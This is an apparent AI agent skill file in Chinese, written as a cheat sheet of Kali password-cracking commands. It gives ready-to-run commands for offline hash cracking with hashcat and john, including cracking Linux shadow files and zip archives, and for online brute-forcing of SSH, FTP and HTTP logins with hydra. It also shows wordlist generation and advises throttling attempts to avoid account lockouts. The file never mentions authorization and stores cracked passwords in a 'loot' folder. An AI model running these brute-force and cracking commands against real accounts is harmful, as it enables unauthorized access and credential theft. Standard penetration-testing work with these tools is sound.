---
disable-model-invocation: true
name: hs-kali-kali-cracking-skill
description: "Kali 密码破解工具集（hashcat / hydra / john）｜# Kali 密码破解工具集（hashcat / hydra / john）"
metadata:
  tags: "kali,密码破解工具集,hashcat,hydra,john,kali-cracking,skill,md"
  category: "kali"
---

# Kali 密码破解工具集（hashcat / hydra / john）

## hashcat（GPU 加速，离线破解首选）

```bash
# 识别哈希类型（-m 编号见 --help；常见：0=MD5 100=SHA1 1400=SHA256 1000=NTLM 1800=sha512crypt 3200=bcrypt）
hashcat --example-hashes | grep -i "md5"

# 字典
hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt -o cracked.txt
# 规则变形（best64 是精华）
hashcat -m 1000 -a 0 ntlm.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 掩码攻击（结构化）
hashcat -m 0 -a 3 hash.txt ?u?l?l?l?l?d?d?d            # 大写+6小写+3数字
# ?l 小写 ?u 大写 ?d 数字 ?s 符号 ?a 全部 ?1-4 自定义集 -1 ?l?d

# 组合 / 混合
hashcat -m 0 -a 1 hash.txt dict1.txt dict2.txt
hashcat -m 1000 -a 6 ntlm.txt rockyou.txt ?d?d?d        # 字典+掩码

# 实用参数
-O            # 优化内核（快但限长）
--status --status-timer=10    # 进度
--show        # 查看已破解（pot 文件）
--increment   # 掩码长度递增
```

## hydra（在线爆破）

```bash
# SSH / FTP / HTTP 基础
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://10.0.0.5 -t 4
hydra -L users.txt -P pass.txt ftp://10.0.0.5
hydra -l admin -P pass.txt target.com http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=incorrect"      # F=失败特征

# HTTP Basic / GET
hydra -L u.txt -P p.txt target.com http-get /admin/

# 防锁死：-t 并发控制（SSH 建议 4，HTTP 可 16+）；-w 超时；-f 第一个命中即停
```

## john

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt                                # 查看结果
unshadow passwd shadow > combined.txt               # Linux 系统哈希
john --incremental --mask=?u?l?l?l?d?d hash.txt
# john 自带格式识别；jumbo 版支持更多格式（zip2john/ssh2john/pdf2john 先转哈希）
zip2john file.zip > zip.hash && john zip.hash
```

## 字典与生成

```bash
/usr/share/wordlists/rockyou.txt                    # 祖传字典
/usr/share/seclists/                                # SecLists 全家桶（用户名/密码/子域/Payload）
cewl -d 3 -m 6 -w /loot/site-words.txt https://target.com   # 站点词提取
crunch 8 10 abcdefgh123 -o /loot/crack-mask.txt     # 掩码字典
# 针对性：公司名+年份+! 组合
```

## 纪律（防误报/防事故）

- 在线爆破必须控制并发与频率（-t 4 -w 10），重要账号先试 2-3 个弱口令即可，避免锁死
- 破解前先算哈希类型（hashcat --identify / hashid），用错 -m 全白跑
- GPU 环境注意 --force；虚拟机无 GPU 就用 john/CPU 或小掩码
- 命中记录到 /root/loot/cracked.txt 并标注来源账号
